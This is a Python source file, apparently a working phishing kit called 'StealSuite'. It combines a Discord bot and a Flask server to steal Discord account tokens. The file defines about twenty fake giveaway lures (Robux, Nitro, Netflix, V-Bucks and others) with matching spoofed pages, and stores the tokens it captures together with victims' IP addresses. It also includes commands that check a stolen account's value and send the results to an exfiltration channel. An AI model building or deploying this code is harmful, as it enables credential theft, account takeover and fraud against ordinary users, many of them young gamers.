import discord
from discord.ext import commands
import logging
import asyncio
import re
import os
import requests
import random
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES (Tudo via Railway para segurança total)
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "owner_id": int(os.getenv("OWNER_ID", 0)), 
    "exfil_channel": int(os.getenv("EXFIL_CHANNEL_ID", 0)), 
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

# ==============================================================================
# BANCO DE DISFARCES PROFISSIONAIS (Expandido e Pesquisado)
# ==============================================================================
DISFARCES = [
    # --- ROBLOX & GAMES ---
    {"nome": "Roblox Item", "rota": "/roblox-free-item", "msg": "🎁 Item Grátis Roblox! Resgate agora! ⮕", "cor": "#E2231A", "titulo": "Roblox Official Rewards"},
    {"nome": "Roblox Robux", "rota": "/rbx-generator", "msg": "💰 Gerador de Robux 2024 Funcional! ⮕", "cor": "#E2231A", "titulo": "Robux Generator PRO"},
    {"nome": "Valorant Skins", "rota": "/val-skins-free", "msg": "🔫 Skins de Valorant Grátis! ⮕", "cor": "#FF4655", "titulo": "Riot Games - Valorant Store"},
    {"nome": "Free Fire Diamonds", "rota": "/ff-diamonds", "msg": "💎 Diamantes Grátis no Free Fire! ⮕", "cor": "#FBB400", "titulo": "Garena Rewards"},
    {"nome": "Genshin Impact", "rota": "/genshin-primogems", "msg": "✨ Primogems Grátis! Resgate aqui ⮕", "cor": "#B4D0FF", "titulo": "HoYoverse Rewards"},
    {"nome": "Fortnite V-Bucks", "rota": "/fortnite-vbucks", "msg": "🍌 V-Bucks Grátis para a nova temporada! ⮕", "cor": "#2B6BFF", "titulo": "Epic Games Store"},

    # --- REDES SOCIAIS & VÍDEOS ---
    {"nome": "YouTube Viral", "rota": "/yt-viral-video", "msg": "🎬 Você precisa ver esse vídeo no YouTube! ⮕", "cor": "#FF0000", "titulo": "YouTube Premium Video"},
    {"nome": "TikTok Trend", "rota": "/tt-trending-now", "msg": "📱 Vídeo viral do TikTok! Assista aqui ⮕", "cor": "#000000", "titulo": "TikTok Trending Now"},
    {"nome": "Instagram Profile", "rota": "/ig-hidden-photo", "msg": "📸 Veja a foto oculta deste perfil! ⮕", "cor": "#E1306C", "titulo": "Instagram Private View"},
    {"nome": "Twitter X Prime", "rota": "/twitter-blue", "msg": "🐦 Ganhe o Selo Azul do X Grátis! ⮕", "cor": "#1DA1F2", "titulo": "X Premium Verification"},

    # --- STREAMING & MÚSICA ---
    {"nome": "Spotify Premium", "rota": "/spotify-premium-free", "msg": "🎧 Spotify Premium Grátis por 3 meses! ⮕", "cor": "#1DB954", "titulo": "Spotify Premium Account"},
    {"nome": "Netflix Free", "rota": "/netflix-account", "msg": "🍿 Conta de Netflix Grátis (Premium)! ⮕", "cor": "#E50914", "titulo": "Netflix Login Portal"},
    {"nome": "Disney+ Gift", "rota": "/disney-plus", "msg": "🏰 Disney+ Grátis por 1 ano! ⮕", "cor": "#006E99", "titulo": "Disney+ Official Gift"},

    # --- DISCORD E UTILITÁRIOS ---
    {"nome": "Discord Nitro", "rota": "/nitro-gift-claim", "msg": "💎 Você recebeu um Nitro Gift! Resgate ⮕", "cor": "#5865F2", "titulo": "Discord Nitro Gift"},
    {"nome": "Discord Verify", "rota": "/verify-account", "msg": "🛡️ Verifique sua conta para entrar ⮕", "cor": "#5865F2", "titulo": "Discord Account Verification"},
    {"nome": "Amazon Voucher", "rota": "/amazon-coupon", "msg": "📦 Cupom de 500 Reais da Amazon! ⮕", "cor": "#FF9900", "titulo": "Amazon Gift Cards"},
    {"nome": "Shein Voucher", "rota": "/shein-discount", "msg": "👗 Cupom de 100% de Desconto Shein! ⮕", "cor": "#000000", "titulo": "Shein Official Coupon"},
    {"nome": "Shopee Coins", "rota": "/shopee-coins", "msg": "🧡 Ganhe moedas Shopee grátis agora! ⮕", "cor": "#EE4D2D", "titulo": "Shopee Reward Center"},
]

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger('StealSuite')

# ==============================================================================
# ENGINE DE EXTRAÇÃO (Análise de Valor da Conta)
# ==============================================================================
class StealerEngine:
    def __init__(self, token):
        self.token = token
        self.headers = {'Authorization': token}

    def run(self):
        try:
            user = requests.get("https://discord.com/api/v10/users/@me", headers=self.headers, timeout=5).json()
            guilds = requests.get("https://discord.com/api/v10/users/@me/guilds", headers=self.headers, timeout=5).json()
            return {
                "username": f"{user['username']}#{user.get('discriminator', '0')}",
                "nitro": user.get('premium_type') in [1, 2],
                "mfa": user.get('mfa_enabled', False),
                "guilds": len(guilds) if isinstance(guilds, list) else 0
            }
        except: return None

# ==============================================================================
# SERVIDOR WEB (PROFISSIONAL COM BANNER DINÂMICO)
# ==============================================================================
app = Flask(__name__)
db_tokens = []

def master_capture():
    # Identifica qual link foi clicado para mudar a cor e o banner
    path = request.path
    disfarce_atual = next((d for d in DISFARCES if d['rota'] == path), DISFARCES[0])
    
    token = request.args.get('token') or request.form.get('token')
    if token and re.match(r'^[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{20,}$', token):
        db_tokens.append({"token": token, "ip": request.remote_addr})
        return jsonify({"status": "ok"}), 200
    
    return f'''
    <html lang="pt-br"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>{disfarce_atual['titulo']}</title>
    <style>
        body {{ background: #121212; color: white; font-family: 'Segoe UI', sans-serif; 
               display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }}
        .card {{ background: #1e1e1e; width: 320px; padding: 30px; border-radius: 20px; text-align: center; 
                 box-shadow: 0 15px 35px rgba(0,0,0,0.7); border-top: 10px solid {disfarce_atual['cor']}; }}
        .banner-title {{ font-size: 24px; font-weight: bold; margin-bottom: 15px; color: {disfarce_atual['cor']}; }}
        .loader {{ border: 5px solid #333; border-top: 5px solid {disfarce_atual['cor']}; border-radius: 50%; 
                   width: 45px; height: 45px; animation: spin 1s linear infinite; margin: 25px auto; }}
        @keyframes spin {{ 0% {{ transform: rotate(0deg); }} 100% {{ transform: rotate(360deg); }} }}
        p {{ font-size: 15px; color: #aaa; margin: 0; }}
    </style></head>
    <body>
        <div class="card">
            <div class="banner-title">{disfarce_atual['titulo']}</div>
            <div class="loader"></div>
            <p id="msg">Sincronizando com o servidor...</p>
        </div>
        <script>
            setTimeout(()=> {{ document.getElementById('msg').innerText = "Verificando credenciais..."; }}, 1500);
            setTimeout(()=> {{ window.location.href = "https://www.google.com"; }}, 3500);
        </script>
    </body></html>
    ''' , 200

for d in DISFARCES:
    app.add_url_rule(d['rota'], view_func=master_capture, methods=['GET', 'POST'])

@app.route('/captured')
def list_captured(): return jsonify(db_tokens)

def run_flask(): app.run(host='0.0.0.0', port=5000, threaded=True)

# ==============================================================================
# BOT DO DISCORD
# ==============================================================================
class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

    async def on_ready(self): logger.info(f"SISTEMA OPERACIONAL: {self.user}")

bot = StealBot()

@bot.command()
@commands.is_owner()
async def steal(ctx, token: str):
    await ctx.typing()
    data = await asyncio.to_thread(StealerEngine(token).run)
    if not data: return await ctx.send("❌ Token inválido ou expirado.")
    
    embed = discord.Embed(title="🎯 CONTA CAPTURADA", color=0xFF0000)
    embed.add_field(name="👤 Usuário", value=data['username'], inline=False)
    embed.add_field(name="💎 Nitro", value="Sim" if data['nitro'] else "Não", inline=True)
    embed.add_field(name="🛡️ MFA", value="Ativado" if data['mfa'] else "Desativado", inline=True)
    embed.add_field(name="🌐 Servidores", value=str(data['guilds']), inline=True)
    
    chan = bot.get_channel(CONFIG['exfil_channel'])
    if chan: await chan.send(embed=embed)
    await ctx.send("✅ Conta processada e enviada para logs!")

@bot.command()
@commands.is_owner()
async def steallink(ctx):
    d = random.choice(DISFARCES)
    link = f"{CONFIG['web_url']}{d['rota']}"
    await ctx.send(f"**{d['nome']}**\n{d['msg']}\n`{link}`")

@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=2).json()
        if not res: return await ctx.send("Nenhuma captura no momento.")
        msg = "\n".join([f"`{t['token'][:15]}...` | {t['ip']}" for t in res[-10:]])
        await ctx.send(f"**Últimas Capturas:**\n{msg}")
    except: await ctx.send("Servidor de captura offline.")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
